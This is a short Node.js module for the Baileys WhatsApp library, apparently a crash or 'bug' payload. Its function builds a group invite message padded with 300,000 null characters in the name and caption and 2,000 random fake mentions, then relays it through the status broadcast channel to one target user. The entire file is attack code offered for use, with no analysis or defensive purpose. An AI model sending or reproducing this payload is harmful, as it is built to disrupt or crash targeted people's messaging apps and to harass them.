'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function groupInInvis(foxspam, target) {
    const generateMessage = {
        groupMentionedMessage: {
            message: {
                groupInviteMessage: {
                    groupJid: "X",
                    inviteCode: "X",
                    inviteExpiration: "X",
                    groupName: "\u0000".repeat(300000),
                    caption: "\u0000".repeat(300000),
                    contextInfo: {
                        mentionedJid: Array.from({
                            length: 2000
                        }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"),
                        isSampled: true,
                        participant: target,
                        remoteJid: "status@broadcast",
                        forwardingScore: 9741,
                        isForwarded: true
                    }
                }
            }
        }
    };

    const msg = generateWAMessageFromContent(target, generateMessage, {});

    await foxspam.relayMessage("status@broadcast", msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: {
                        jid: target
                    },
                    content: undefined
                }]
            }]
        }]
    });
}

module.exports = { groupInInvis: groupInInvis };
